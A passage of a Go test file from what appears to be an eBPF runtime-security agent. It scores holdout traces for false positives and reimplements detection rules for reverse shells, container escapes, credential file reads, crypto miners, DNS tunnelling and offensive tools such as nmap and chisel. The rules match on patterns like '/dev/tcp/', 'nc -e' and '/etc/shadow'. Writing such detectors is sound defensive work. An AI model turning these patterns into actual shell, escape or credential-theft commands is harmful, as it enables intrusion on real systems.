	}
	if report.Results[1].FalsePositiveCount != 1 {
		t.Fatalf("incident false positive count = %d, want 1", report.Results[1].FalsePositiveCount)
	}
	if report.Recall != 0 || report.IncidentTraces != 1 || report.CleanTraces != 1 {
		t.Fatalf("unexpected report: %+v", report)
	}
}

func TestHoldoutFalsePositiveCountCountsRepeatedForbiddenAlerts(t *testing.T) {
	trace := HoldoutTrace{
		HoldoutTraceInput: HoldoutTraceInput{ID: "repeat-fp", HostID: "host-repeat-fp"},
		Name:              "repeated forbidden alerts",
		Category:          "incident",
		ForbiddenRules:    []string{ebpf.RuleCryptoMiner},
	}
	obs := HoldoutObserved{
		PrimaryAlerts: []models.RuntimeEvent{
			{RuleID: ebpf.RuleCryptoMiner},
			{RuleID: ebpf.RuleCryptoMiner},
			{RuleID: ebpf.RuleCryptoMiner},
		},
	}
	result := ScoreHoldoutTrace(trace, obs)
	if result.FalsePositiveCount != 3 {
		t.Fatalf("false positive count = %d, want 3", result.FalsePositiveCount)
	}
	if len(result.FalsePositives) != 1 || result.FalsePositives[0] != ebpf.RuleCryptoMiner {
		t.Fatalf("false positives = %v, want unique crypto miner rule", result.FalsePositives)
	}
	if result.Passed {
		t.Fatal("incident trace with forbidden alerts passed")
	}
	acrossSources := HoldoutObserved{
		PrimaryAlerts: []models.RuntimeEvent{{RuleID: ebpf.RuleCryptoMiner}},
		BurstAlerts:   []ebpf.BehavioralAlert{{Match: ebpf.DetectionMatch{RuleID: ebpf.RuleCryptoMiner}}},
		ChainAlerts:   []ebpf.BehavioralAlert{{Match: ebpf.DetectionMatch{RuleID: ebpf.RuleCryptoMiner}}},
	}
	result = ScoreHoldoutTrace(trace, acrossSources)
	if result.FalsePositiveCount != 3 {
		t.Fatalf("cross-source false positive count = %d, want 3", result.FalsePositiveCount)
	}
	if len(result.FalsePositives) != 1 || result.FalsePositives[0] != ebpf.RuleCryptoMiner {
		t.Fatalf("cross-source false positives = %v", result.FalsePositives)
	}
	report := EvaluateHoldoutCorpusWith("v", []HoldoutTrace{trace}, func(HoldoutTraceInput) HoldoutObserved {
		return acrossSources
	})
	if report.FalsePositiveCount != 3 {
		t.Fatalf("report false positive count = %d, want 3", report.FalsePositiveCount)
	}
}

func holdoutV021IsRE2Space(c byte) bool {
	return c == ' ' || c == '\t' || c == '\n' || c == '\r' || c == '\f'
}

func holdoutV021IsNsenterDelim(c byte) bool {
	return holdoutV021IsRE2Space(c) || c == ';' || c == '|' || c == '&'
}

// holdoutV021NsenterTarget matches 9c79207 nsenterTargetRe without importing regexp.
func holdoutV021NsenterTarget(hay string) bool {
	if strings.Contains(hay, "/proc/1/ns/") {
		return true
	}
	for i := 0; i < len(hay); i++ {
		if i > 0 && !holdoutV021IsNsenterDelim(hay[i-1]) {
			continue
		}
		if strings.HasPrefix(hay[i:], "-t") {
			j := i + 2
			if j < len(hay) && holdoutV021IsRE2Space(hay[j]) {
				j++
			}
			if j < len(hay) && hay[j] == '1' && (j+1 == len(hay) || holdoutV021IsNsenterDelim(hay[j+1])) {
				return true
			}
		}
		if strings.HasPrefix(hay[i:], "--target") {
			j := i + len("--target")
			if j < len(hay) && (hay[j] == '=' || hay[j] == ' ') {
				j++
				if j < len(hay) && hay[j] == '1' && (j+1 == len(hay) || holdoutV021IsNsenterDelim(hay[j+1])) {
					return true
				}
			}
		}
	}
	return false
}

var holdoutV021CredentialTrustedBinaries = map[string]struct{}{
	"sshd": {}, "sudo": {}, "su": {}, "passwd": {}, "login": {}, "chpasswd": {},
	"unix_chkpwd": {}, "chage": {}, "useradd": {}, "usermod": {}, "userdel": {},
	"groupadd": {}, "groupmod": {}, "groupdel": {}, "gpasswd": {}, "vipw": {},
	"vigr": {}, "pwck": {}, "grpck": {}, "cron": {}, "crond": {}, "systemd": {},
	"(systemd)": {}, "systemd-userwork": {}, "systemd-userwor": {}, "systemd-homed": {},
	"vulnfrog-agent": {},
}

var holdoutV021PrivEscTrustedBinaries = map[string]struct{}{
	"sudo": {}, "su": {}, "sshd": {}, "login": {}, "passwd": {}, "systemd": {},
	"(systemd)": {}, "systemd-userwork": {}, "systemd-userwor": {}, "systemd-homed": {},
	"cron": {}, "crond": {}, "polkit-agent-helper-1": {}, "pkexec": {},
	"newgrp": {}, "gpasswd": {}, "chsh": {}, "chfn": {},
	"dbus-daemon-launch-helper": {}, "vulnfrog-agent": {},
}

var holdoutV021SuspiciousOutboundDaemons = map[string]struct{}{
	"nginx": {}, "apache2": {}, "httpd": {}, "caddy": {}, "postgres": {},
	"postgresql": {}, "mysqld": {}, "mariadbd": {}, "redis-server": {},
	"mongod": {}, "memcached": {}, "elasticsearch": {},
}

var holdoutV021DNSTunnelBinaries = map[string]struct{}{
	"iodine": {}, "iodined": {}, "dnscat": {}, "dnscat2": {},
	"dns2tcp": {}, "dns2tcpc": {}, "godoh": {},
}

var holdoutV021TrustedDNSResolvers = map[string]struct{}{
	"systemd-resolved": {}, "systemd-resolve": {}, "dnsmasq": {}, "unbound": {},
	"named": {}, "bind9": {}, "coredns": {}, "chronyd": {}, "ntpd": {},
	"networkmanager": {}, "systemd-networkd": {}, "systemd-network": {}, "vulnfrog-agent": {},
}

var holdoutV021BindUtilityBinaries = map[string]struct{}{
	"sh": {}, "bash": {}, "dash": {}, "ash": {}, "zsh": {},
	"nc": {}, "ncat": {}, "netcat": {}, "socat": {},
	"python": {}, "python3": {}, "perl": {}, "php": {}, "ruby": {},
	"curl": {}, "wget": {},
}

var holdoutV021ContainerEscapeMarkers = []string{
	"/proc/1/ns/", "/proc/1/root", "release_agent", "notify_on_release", "core_pattern", "uevent_helper",
}

var holdoutV021UnshareEscapeFlags = map[string]struct{}{
	"-r": {}, "--map-root-user": {}, "-U": {}, "-m": {}, "-p": {}, "-n": {},
	"--user": {}, "--mount": {}, "--pid": {}, "--net": {},
}

var holdoutV021CryptoMinerMarkers = []string{
	"xmrig", "ethminer", "cpuminer", "nbminer", "kdevtmpfsi", "kinsing",
	"stratum+tcp://", "stratum+ssl://", "stratum2+tcp://", "--donate-level",
}

var holdoutV021OffensiveToolingBinaries = map[string]struct{}{
	"artex": {}, "nmap": {}, "masscan": {}, "linpeas": {}, "pspy": {},
	"chisel": {}, "ligolo": {}, "sliver": {}, "hydra": {}, "sqlmap": {},
	"nikto": {}, "gobuster": {}, "ffuf": {}, "msfconsole": {},
}

var holdoutV021ArgsLauncherCommands = map[string]struct{}{
	"sh": {}, "bash": {}, "dash": {}, "zsh": {}, "ash": {}, "ksh": {},
	"python": {}, "python3": {}, "perl": {}, "ruby": {}, "php": {},
	"env": {}, "sudo": {}, "nohup": {}, "timeout": {}, "nice": {},
	"setsid": {}, "strace": {}, "xargs": {},
}

var holdoutV021NonExecutableExtensions = map[string]struct{}{
	".log": {}, ".txt": {}, ".md": {}, ".yml": {}, ".yaml": {}, ".json": {},
	".conf": {}, ".cfg": {}, ".ini": {}, ".gz": {}, ".tar": {}, ".zip": {},
	".service": {}, ".unit": {}, ".1": {}, ".8": {},
}

var holdoutV021InteractiveShells = map[string]struct{}{
	"sh": {}, "bash": {}, "dash": {}, "ash": {}, "zsh": {},
}

type holdoutV021View struct {
	evt                 *models.RuntimeEvent
	comm, exe, args     string
	filePath            string
	baseComm, baseExe   string
	lowerHay, lowerFile string
	argsFields          []string
	hayFields           []string
}

func holdoutV021NewView(evt *models.RuntimeEvent) *holdoutV021View {
	v := &holdoutV021View{
		evt:      evt,
		comm:     strings.TrimSpace(evt.Comm),
		exe:      strings.TrimSpace(evt.Exe),
		args:     strings.TrimSpace(evt.Args),
		filePath: strings.TrimSpace(evt.FilePath),
	}
	if v.comm != "" {
		v.baseComm = strings.ToLower(filepath.Base(v.comm))
	}
	if v.exe != "" {
		v.baseExe = strings.ToLower(filepath.Base(v.exe))
	}
	return v
}

func (v *holdoutV021View) hay() string {
	if v.lowerHay == "" {
		v.lowerHay = holdoutV021LowerAll(v.comm, v.exe, v.args)
	}
	return v.lowerHay
}

func (v *holdoutV021View) fileHay() string {
	if v.lowerFile == "" {
		v.lowerFile = strings.ToLower(v.filePath + " " + v.args)
	}
	return v.lowerFile
}

func (v *holdoutV021View) arguments() []string {
	if v.argsFields == nil {
		v.argsFields = strings.Fields(v.args)
	}
	return v.argsFields
}

func (v *holdoutV021View) tokens() []string {
	if v.hayFields == nil {
		v.hayFields = strings.Fields(v.hay())
		for i, t := range v.hayFields {
			v.hayFields[i] = strings.Trim(t, "\"'`()[]{}<>,;|&")
		}
	}
	return v.hayFields
}

func holdoutV021LowerAll(parts ...string) string {
	kept := make([]string, 0, len(parts))
	for _, p := range parts {
		if p = strings.TrimSpace(p); p != "" {
			kept = append(kept, p)
		}
	}
	return strings.ToLower(strings.Join(kept, " "))
}

func holdoutV021Base(raw string) string {
	raw = strings.TrimSuffix(strings.TrimSpace(raw), " (deleted)")
	if raw == "" {
		return ""
	}
	return strings.ToLower(filepath.Base(raw))
}

func holdoutV021BinaryNames(evt *models.RuntimeEvent) []string {
	var names []string
	for _, p := range []string{evt.Comm, evt.Exe} {
		p = strings.TrimSpace(p)
		if p == "" {
			continue
		}
		names = append(names, strings.ToLower(filepath.Base(p)))
	}
	return names
}

func holdoutV021TrustedBinaryPath(exe string) bool {
	if exe == "" || exe != path.Clean(exe) {
		return false
	}
	if exe == "/usr/local/bin/vulnfrog-agent" {
		return true
	}
	for _, prefix := range []string{"/usr/sbin/", "/sbin/", "/usr/bin/", "/bin/", "/usr/lib/", "/usr/libexec/", "/lib/systemd/"} {
		if strings.HasPrefix(exe, prefix) {
			return true
		}
	}
	return false
}

func (v *holdoutV021View) hasAnyBinary(set map[string]struct{}) bool {
	name := v.baseComm
	if exe := strings.TrimSuffix(v.exe, " (deleted)"); exe != "" {
		if !holdoutV021TrustedBinaryPath(exe) {
			return false
		}
		name = v.baseExe
		if exe != v.exe {
			name = strings.ToLower(filepath.Base(exe))
		}
	}
	_, ok := set[name]
	return ok
}

func holdoutV021HasInteractiveShell(fields []string) bool {
	for i, token := range fields {
		if token == "" {
			continue
		}
		if _, ok := holdoutV021InteractiveShells[filepath.Base(token)]; !ok {
			continue
		}
		for _, flag := range fields[i+1:] {
			if flag == "-i" || flag == "-ic" || flag == "-li" {
				return true
			}
			if !strings.HasPrefix(flag, "-") {
				break
			}
		}
	}
	return false
}

func holdoutV021HasCommandToken(fields []string, names ...string) bool {
	for _, tok := range fields {
		if tok == "" {
			continue
		}
		base := filepath.Base(tok)
		for _, name := range names {
			if base == name {
				return true
			}
		}
	}
	return false
}

func holdoutV021HasExactToken(fields []string, want string) bool {
	for _, tok := range fields {
		if tok == want {
			return true
		}
	}
	return false
}

func holdoutV021IsDigits(s string) bool {
	if s == "" {
		return false
	}
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return false
		}
	}
	return true
}

func holdoutV021IsVersionedAfter(name, base string, maxParts int) bool {
	if !strings.HasPrefix(name, base+".") {
		return false
	}
	parts := strings.Split(name[len(base)+1:], ".")
	if len(parts) == 0 || len(parts) > maxParts {
		return false
	}
	for _, part := range parts {
		if !holdoutV021IsDigits(part) {
			return false
		}
	}
	return true
}

func holdoutV021IsExactOrVersioned(name, base string) bool {
	if name == base {
		return true
	}
	return holdoutV021IsVersionedAfter(name, base, 1)
}

func holdoutV021IsPerl5Versioned(name string) bool {
	return holdoutV021IsVersionedAfter(name, "perl5", 2)
}

func holdoutV021IsPython3Name(name string) bool {
	return holdoutV021IsExactOrVersioned(name, "python3")
}

func holdoutV021IsPerlInterpreterName(name string) bool {
	return name == "perl" || holdoutV021IsPerl5Versioned(name)
}

func holdoutV021IsPythonInterpreterName(name string) bool {
	return name == "python" || holdoutV021IsPython3Name(name)
}

func holdoutV021IsRootMaintenanceInterpreter(name string) bool {
	return holdoutV021IsPerlInterpreterName(name) || holdoutV021IsPythonInterpreterName(name)
}

func holdoutV021IsRootMaintenanceBinary(name string) bool {
	return holdoutV021IsRootMaintenanceInterpreter(name) || name == "needrestart" || name == "unattended-upgrade"
}

func holdoutV021IsPerlCompatibleIdentity(name string) bool {
	return holdoutV021IsPerlInterpreterName(name) || name == "frontend" || name == "needrestart"
}

func holdoutV021IsPythonCompatibleIdentity(name string) bool {
	return holdoutV021IsPythonInterpreterName(name) || name == "unattended-upgr" || name == "unattended-upgrade"
}

func holdoutV021RootMaintenanceScriptFamily(script string) string {
	switch script {
	case "/usr/sbin/needrestart", "/usr/share/debconf/frontend":
		return "perl"
	case "/usr/bin/unattended-upgrade", "/usr/share/unattended-upgrades/unattended-upgrade-shutdown":
		return "python"
	}
	switch {
	case strings.HasPrefix(script, "/usr/lib/needrestart/"):
		return "perl"
	case strings.HasPrefix(script, "/usr/lib/update-notifier/"):
		return "python"
	}
	return ""
}

func holdoutV021RootMaintenanceCorroborated(identity, interp, script string) bool {
	family := holdoutV021RootMaintenanceScriptFamily(script)
	switch family {
	case "perl":
		if !holdoutV021IsPerlCompatibleIdentity(identity) {
			return false
		}
		return interp == "" || holdoutV021IsPerlInterpreterName(interp)
	case "python":
		if !holdoutV021IsPythonCompatibleIdentity(identity) {
			return false
		}
		return interp == "" || holdoutV021IsPythonInterpreterName(interp)
	}
	if holdoutV021IsPerlInterpreterName(interp) {
		return holdoutV021IsPerlCompatibleIdentity(identity)
	}
	if holdoutV021IsPythonInterpreterName(interp) {
		return holdoutV021IsPythonCompatibleIdentity(identity)
	}
	return holdoutV021IsRootMaintenanceInterpreter(identity)
}

func holdoutV021IsInterpreterLeadingFlag(interp, flag string) bool {
	if holdoutV021IsPerlInterpreterName(interp) {
		switch flag {
		case "-w", "-T", "--":
			return true
		}
		return false
	}
	if holdoutV021IsPythonInterpreterName(interp) {
		switch flag {
		case "-u", "-B", "-s", "-S", "-E", "-I", "--":
			return true
		}
	}
	return false
}

func holdoutV021ValidNeedrestartArgs(args []string) bool {
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "-q", "-v", "-b", "-p", "-k", "-l", "-n":
		case "-m":
			if i+1 >= len(args) {
				return false
			}
			switch args[i+1] {
			case "e", "a", "u", "i", "l":
			default:
				return false
			}
			i++
		case "-r":
			if i+1 >= len(args) {
				return false
			}
			switch args[i+1] {
			case "i", "a", "l":
			default:
				return false
			}
			i++
		default:
			return false
		}
	}
	return true
}

var holdoutV021UnattendedUpgradeAllowedFlags = map[string]struct{}{
	"-d": {}, "--debug": {}, "-v": {}, "--verbose": {}, "--dry-run": {},
	"--download-only": {}, "--minimal-upgrade-steps": {}, "--no-minimal-upgrade-steps": {},
	"--wait-for-signal": {}, "--stop-only": {},
}

func holdoutV021ValidUnattendedUpgradeArgs(args []string) bool {
	for _, arg := range args {
		if _, ok := holdoutV021UnattendedUpgradeAllowedFlags[arg]; !ok {
			return false
		}
	}
	return true
}

var holdoutV021GenericMaintenanceScriptFlags = map[string]struct{}{
	"--force": {}, "--quiet": {}, "--verbose": {}, "--debug": {}, "--dry-run": {},
}

func holdoutV021ValidGenericMaintenanceScriptArgs(args []string) bool {
	for _, arg := range args {
		if _, ok := holdoutV021GenericMaintenanceScriptFlags[arg]; !ok {
			return false
		}
	}
	return true
}

func holdoutV021ValidRootMaintenanceScriptArgs(script string, args []string) bool {
	switch script {
	case "/usr/sbin/needrestart", "/usr/lib/needrestart/apt-pinvoke":
		return holdoutV021ValidNeedrestartArgs(args)
	case "/usr/bin/unattended-upgrade", "/usr/share/unattended-upgrades/unattended-upgrade-shutdown":
		return holdoutV021ValidUnattendedUpgradeArgs(args)
	case "/usr/lib/update-notifier/update-motd-updates-available":
		return len(args) == 0 || (len(args) == 1 && args[0] == "--force")
	}
	switch {
	case strings.HasPrefix(script, "/usr/lib/update-notifier/"),
		strings.HasPrefix(script, "/usr/lib/needrestart/"),
		strings.HasPrefix(script, "/usr/lib/apt/"),
		strings.HasPrefix(script, "/usr/lib/ubuntu-advantage/"):
		return holdoutV021ValidGenericMaintenanceScriptArgs(args)
	}
	return false
}

func holdoutV021IsRootMaintenanceDirectScript(raw string) bool {
	if raw == "" || raw != path.Clean(raw) {
		return false
	}
	switch raw {
	case "/usr/sbin/needrestart", "/usr/bin/unattended-upgrade", "/usr/share/unattended-upgrades/unattended-upgrade-shutdown":
		return true
	}
	return false
}

func holdoutV021IsRootNeedrestartLibScript(raw string) bool {
	if raw == "" || raw != path.Clean(raw) || !holdoutV021IsSafeMaintenanceArg(raw) {
		return false
	}
	const prefix = "/usr/lib/needrestart/"
	return strings.HasPrefix(raw, prefix) && len(raw) > len(prefix)
}

func holdoutV021CleanPath(raw string) string {
	trimmed := strings.TrimSpace(raw)
	if trimmed == "" {
		return ""
	}
	clean := path.Clean(trimmed)
	if !strings.HasPrefix(clean, "/") || clean == "/" {
		return ""
	}
	return clean
}

func holdoutV021HasControlChar(s string) bool {
	for i := 0; i < len(s); i++ {
		if s[i] < 0x20 || s[i] == 0x7f {
			return true
		}
	}
	return false
}

func holdoutV021IsTruncatedOrControlArgs(raw string) bool {
	return len(raw) >= 2048 || strings.HasSuffix(raw, " [truncated]") || holdoutV021HasControlChar(raw)
}

func (v *holdoutV021View) rootMaintenanceIdentity() (string, bool) {
	if v.exe != "" {
		exe := strings.TrimSuffix(v.exe, " (deleted)")
		if !holdoutV021TrustedBinaryPath(exe) {
			return "", false
		}
		name := holdoutV021Base(exe)
		if !holdoutV021IsRootMaintenanceBinary(name) {
			return "", false
		}
		return name, true
	}
	name := v.baseComm
	if !holdoutV021IsRootMaintenanceBinary(name) && name != "frontend" && name != "unattended-upgr" {
		return "", false
	}
	return name, true
}

func (v *holdoutV021View) isTrustedRootMaintenanceShadowRead() bool {
	if v.evt.UID != 0 {
		return false
	}
	if v.evt.Kind != models.RuntimeKindFileOpen && !(v.evt.Kind == "" && v.filePath != "") {
		return false
	}
	switch holdoutV021CleanPath(v.filePath) {
	case "/etc/shadow", "/etc/gshadow":
	default:
		return false
	}
	rawArgs := v.evt.Args
	if holdoutV021IsTruncatedOrControlArgs(rawArgs) || strings.ContainsAny(rawArgs, ";|&`$<>") || strings.Contains(rawArgs, "..") {
		return false
	}
	lowerArgs := strings.ToLower(v.args)
	for _, marker := range []string{"/etc/shadow", "/etc/gshadow", "/etc/security/opasswd", "/root/.ssh/id_"} {
		if strings.Contains(lowerArgs, marker) {
			return false
		}
	}
	identity, ok := v.rootMaintenanceIdentity()
	if !ok {
		return false
	}
	fields := v.arguments()
	if len(fields) == 0 {
		return false
	}
	i := 0
	argvInterp := ""
	if interp := holdoutV021Base(fields[0]); holdoutV021IsRootMaintenanceInterpreter(interp) {
		if strings.Contains(fields[0], "/") && !holdoutV021TrustedBinaryPath(fields[0]) {
			return false
		}
		argvInterp = interp
		i++
		for i < len(fields) && strings.HasPrefix(fields[i], "-") {
			if !holdoutV021IsInterpreterLeadingFlag(interp, fields[i]) {
				return false
			}
			i++
		}
	} else if strings.HasPrefix(fields[0], "-") {
		return false
	}
	if i >= len(fields) {
		return false
	}
	script := fields[i]
	if script != path.Clean(script) {
		return false
	}
	rest := fields[i+1:]
	if script == "/usr/share/debconf/frontend" {
		if !holdoutV021RootMaintenanceCorroborated(identity, argvInterp, script) {
			return false
		}
		if len(rest) == 0 {
			return false
		}
		target := rest[0]
		if target != path.Clean(target) {
			return false
		}
		if !holdoutV021IsRootMaintenanceDirectScript(target) && !holdoutV021IsRootNeedrestartLibScript(target) {
			return false
		}
		script = target
		rest = rest[1:]
	} else if !holdoutV021IsRootMaintenanceDirectScript(script) {
		return false
	} else if !holdoutV021RootMaintenanceCorroborated(identity, argvInterp, script) {
		return false
	}
	return holdoutV021ValidRootMaintenanceScriptArgs(script, rest)
}

func (v *holdoutV021View) isReverseShell() bool {
	hay := v.hay()
	if strings.Contains(hay, "/dev/tcp/") || strings.Contains(hay, "/dev/udp/") {
		return true
	}
	if holdoutV021HasInteractiveShell(v.tokens()) {
		return true
	}
	if holdoutV021HasCommandToken(v.tokens(), "nc", "ncat", "netcat") &&
		(holdoutV021HasExactToken(v.tokens(), "-e") || holdoutV021HasExactToken(v.tokens(), "-c") ||
			holdoutV021HasExactToken(v.tokens(), "--exec") || holdoutV021HasExactToken(v.tokens(), "--sh-exec")) {
		return true
	}
	if holdoutV021HasCommandToken(v.tokens(), "socat") && strings.Contains(hay, "exec:") {
		return true
	}
	if holdoutV021HasCommandToken(v.tokens(), "python", "python3") && strings.Contains(hay, "socket") {
		if strings.Contains(hay, "dup2") || strings.Contains(hay, "pty.spawn") ||
			(strings.Contains(hay, "subprocess") && strings.Contains(hay, "connect")) {
			return true
		}
	}
	if holdoutV021HasCommandToken(v.tokens(), "perl") && strings.Contains(hay, "socket") &&
		(strings.Contains(hay, "exec") || strings.Contains(hay, "/bin/sh")) {
		return true
	}
	if holdoutV021HasCommandToken(v.tokens(), "php") && strings.Contains(hay, "fsockopen") &&
		(strings.Contains(hay, "exec") || strings.Contains(hay, "proc_open") || strings.Contains(hay, "/bin/sh")) {
		return true
	}
	if holdoutV021HasCommandToken(v.tokens(), "mkfifo") &&
		(holdoutV021HasCommandToken(v.tokens(), "nc", "ncat", "telnet") || strings.Contains(hay, "/bin/sh")) {
		return true
	}
	return false
}

func holdoutV021HasRealContainerID(id string) bool {
	trimmed := strings.TrimSpace(id)
	return trimmed != "" && !strings.EqualFold(trimmed, "host")
}

func holdoutV021HasUnshareEscapeFlags(fields []string) bool {
	for _, raw := range fields {
		tok := strings.Trim(raw, "\"'`()[]{}<>,;|&")
		if _, ok := holdoutV021UnshareEscapeFlags[tok]; ok {
			return true
		}
		if len(tok) > 2 && tok[0] == '-' && tok[1] != '-' {
			for i := 1; i < len(tok); i++ {
				switch tok[i] {
				case 'r', 'U', 'm', 'p', 'n':
					return true
				}
			}
		}
	}
	return false
}

func (v *holdoutV021View) isContainerEscape() bool {
	hay := v.hay()
	if holdoutV021HasCommandToken(v.tokens(), "nsenter") && holdoutV021NsenterTarget(hay) {
		return true
	}
	if holdoutV021HasCommandToken(v.tokens(), "mount") &&
		(strings.Contains(hay, "/proc/1/root") || strings.Contains(hay, "release_agent")) {
		return true
	}
	if holdoutV021HasRealContainerID(v.evt.ContainerID) {
		combined := v.fileHay()
		if strings.Contains(combined, "/var/run/docker.sock") ||
			strings.Contains(combined, "/run/docker.sock") ||
			strings.Contains(combined, "/run/containerd/containerd.sock") {
			return true
		}
		if holdoutV021HasCommandToken(v.tokens(), "nsenter") {
			return true
		}
		if holdoutV021HasCommandToken(v.tokens(), "unshare") && holdoutV021HasUnshareEscapeFlags(v.arguments()) {
			return true
		}
		if v.evt.Kind == models.RuntimeKindFileOpen || v.evt.Kind == models.RuntimeKindExec || v.evt.Kind == "" {
			access := strings.ToLower(v.filePath + " " + v.exe + " " + v.args)
			for _, marker := range holdoutV021ContainerEscapeMarkers {
				if strings.Contains(access, marker) {
					return true
				}
			}
		}
	}
	return false
}

func (v *holdoutV021View) isMemfdExec() bool {
	if v.evt.Kind != "" && v.evt.Kind != models.RuntimeKindExec {
		return false
	}
	exe := v.evt.Exe
	if strings.HasPrefix(exe, "/memfd:") || strings.Contains(exe, "memfd:") || strings.HasPrefix(exe, "/dev/shm/") {
		return true
	}
	if fields := v.arguments(); len(fields) > 0 && strings.HasPrefix(fields[0], "/dev/shm/") {
		return true
	}
	return false
}

func (v *holdoutV021View) isCryptoMiner() bool {
	hay := v.hay()
	for _, marker := range holdoutV021CryptoMinerMarkers {
		if strings.Contains(hay, marker) {
			return true
		}
	}
	return false
}

func (v *holdoutV021View) isCredentialAccess() bool {
	if v.hasAnyBinary(holdoutV021CredentialTrustedBinaries) {
		return false
	}
	if v.isTrustedRootMaintenanceShadowRead() {
		return false
	}
	hay := v.fileHay()
	if strings.Contains(hay, "/etc/shadow") || strings.Contains(hay, "/etc/gshadow") ||
		strings.Contains(hay, "/etc/security/opasswd") {
		return true
	}
	for _, tok := range strings.Fields(hay) {
		tok = strings.Trim(tok, "\"'`()[]{}<>,;|&")
		if strings.HasPrefix(tok, "/root/.ssh/id_") && !strings.HasSuffix(tok, ".pub") {
			return true
		}
	}
	return false
}

func (v *holdoutV021View) isUnexpectedPrivEsc() bool {
	if v.evt.Kind != models.RuntimeKindPrivEsc || v.evt.UID != 0 {
		return false
	}
	return !v.hasAnyBinary(holdoutV021PrivEscTrustedBinaries)
}

func (v *holdoutV021View) isSuspiciousOutbound() bool {
	if v.evt.Kind != models.RuntimeKindNetConnect || !ebpf.IsPublicIP(v.evt.DestIP) {
		return false
	}
	for _, name := range [...]string{v.baseComm, v.baseExe} {
		if _, ok := holdoutV021SuspiciousOutboundDaemons[name]; ok {
			return true
		}
	}
	return false
}

func (v *holdoutV021View) isSuspiciousDNS() bool {
	if v.evt.Kind == "" || v.evt.Kind == models.RuntimeKindExec {
		for _, name := range holdoutV021BinaryNames(v.evt) {
			if _, ok := holdoutV021DNSTunnelBinaries[name]; ok {
				return true
			}
		}
	}
	if v.evt.Kind != models.RuntimeKindNetConnect || v.evt.DestPort != 53 || !ebpf.IsPublicIP(v.evt.DestIP) {
		return false
	}
	for _, name := range [...]string{v.baseComm, v.baseExe} {
		if _, ok := holdoutV021TrustedDNSResolvers[name]; ok {
			return false
		}
	}
	return true
}

func (v *holdoutV021View) isUnexpectedBind() bool {
	if v.evt.Kind != models.RuntimeKindNetBind || v.evt.DestPort == 0 {
		return false
	}
	for _, name := range [...]string{v.baseComm, v.baseExe} {
		if _, ok := holdoutV021BindUtilityBinaries[name]; ok {
			return true
		}
		if holdoutV021IsPythonInterpreterName(name) || holdoutV021IsPerlInterpreterName(name) {
			return true
		}
	}
	return false
}

func holdoutV021NormalizeToolName(raw string) string {
	raw = strings.TrimSpace(raw)
	raw = strings.Trim(raw, "\"'`()[]{}<>,;|&")
	if raw == "" {
		return ""
	}
	raw = strings.TrimSuffix(raw, " (deleted)")
	raw = strings.ToLower(filepath.Base(raw))
	if ext := filepath.Ext(raw); ext != "" {
		if _, blocked := holdoutV021NonExecutableExtensions[ext]; blocked {
			return ""
		}
	}
	for _, suffix := range []string{".sh", ".py", ".pl", ".rb", ".elf", ".exe", ".bin"} {
		raw = strings.TrimSuffix(raw, suffix)
	}
	return raw
}

func holdoutV021IsASCIILetter(c byte) bool {
	return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')
}

func holdoutV021OffensiveToolMatch(raw string) string {
	name := holdoutV021NormalizeToolName(raw)
	if name == "" {
		return ""
	}
	if _, ok := holdoutV021OffensiveToolingBinaries[name]; ok {
		return name
	}
	for tool := range holdoutV021OffensiveToolingBinaries {
		if !strings.HasPrefix(name, tool) {
			continue
		}
		rest := name[len(tool):]
		if rest == "" || !holdoutV021IsASCIILetter(rest[0]) {
			return tool
		}
	}
	return ""
}

func (v *holdoutV021View) isOffensiveTooling() bool {
	switch v.evt.Kind {
	case "", models.RuntimeKindExec, models.RuntimeKindNetConnect, models.RuntimeKindFileOpen:
	default:
		return false
	}
	if holdoutV021OffensiveToolMatch(v.evt.Comm) != "" || holdoutV021OffensiveToolMatch(v.evt.Exe) != "" {
		return true
	}
	if v.evt.Kind != "" && v.evt.Kind != models.RuntimeKindExec {
		return false
	}
	fields := v.arguments()
	if len(fields) == 0 {
		return false
	}
	if holdoutV021OffensiveToolMatch(fields[0]) != "" {
		return true
	}
	if _, ok := holdoutV021ArgsLauncherCommands[holdoutV021Base(fields[0])]; !ok {
		return false
	}
	for _, field := range fields[1:] {
		if holdoutV021OffensiveToolMatch(field) != "" {
			return true
		}
	}
	return false
}

func holdoutV021Evaluate(evt *models.RuntimeEvent, allowlist []string) (ebpf.DetectionMatch, bool) {
	if evt == nil {
		return ebpf.DetectionMatch{}, false
	}
	if len(allowlist) > 0 && ebpf.MatchesAllowlist(evt, allowlist) {
		return ebpf.DetectionMatch{}, false
	}
	v := holdoutV021NewView(evt)
	rules := []struct {
		id string
		fn func() bool
	}{
		{ebpf.RuleReverseShell, v.isReverseShell},
		{ebpf.RuleContainerEscape, v.isContainerEscape},
		{ebpf.RuleMemfdExec, v.isMemfdExec},
		{ebpf.RuleOffensiveTooling, v.isOffensiveTooling},
		{ebpf.RuleCryptoMiner, v.isCryptoMiner},
		{ebpf.RuleCredentialAccess, v.isCredentialAccess},
		{ebpf.RuleUnexpectedPrivEsc, v.isUnexpectedPrivEsc},
		{ebpf.RuleSuspiciousOutbound, v.isSuspiciousOutbound},
		{ebpf.RuleSuspiciousDNS, v.isSuspiciousDNS},
		{ebpf.RuleUnexpectedBind, v.isUnexpectedBind},
	}
	for _, rule := range rules {
		if !rule.fn() {
			continue
		}
		if len(allowlist) > 0 && ebpf.MatchesAllowlistForRule(evt, rule.id, allowlist) {
			continue
		}
		match, ok := ebpf.RuleMetadata(rule.id)
		if !ok {
			return ebpf.DetectionMatch{}, false
		}
		return match, true
	}
	return ebpf.DetectionMatch{}, false
}

func holdoutV021StageForRule(ruleID string) (string, bool) {
	switch ruleID {
	case ebpf.RuleOffensiveTooling:
		return ebpf.StageOffensiveTool, true
	case ebpf.RuleCredentialAccess:
		return ebpf.StageCredentialAccess, true
	case ebpf.RuleCanaryAccess:
		return ebpf.StageCanaryAccess, true
	case ebpf.RuleSuspiciousOutbound, ebpf.RuleSuspiciousDNS:
		return ebpf.StageOutboundC2, true
	case ebpf.RuleReverseShell, ebpf.RuleUnexpectedBind:
		return ebpf.StageReverseShell, true
	case ebpf.RuleContainerEscape:
		return ebpf.StageContainerEscape, true
	case ebpf.RuleUnexpectedPrivEsc:
		return ebpf.StagePrivEsc, true
	}
	return "", false
}

const (
	holdoutV021KillChainWindow       = 5 * time.Minute
	holdoutV021ReconWindow           = 30 * time.Second
	holdoutV021ExploitWindow         = 30 * time.Second
	holdoutV021ReconProbeThreshold   = 6
	holdoutV021ExploitEventThreshold = 8
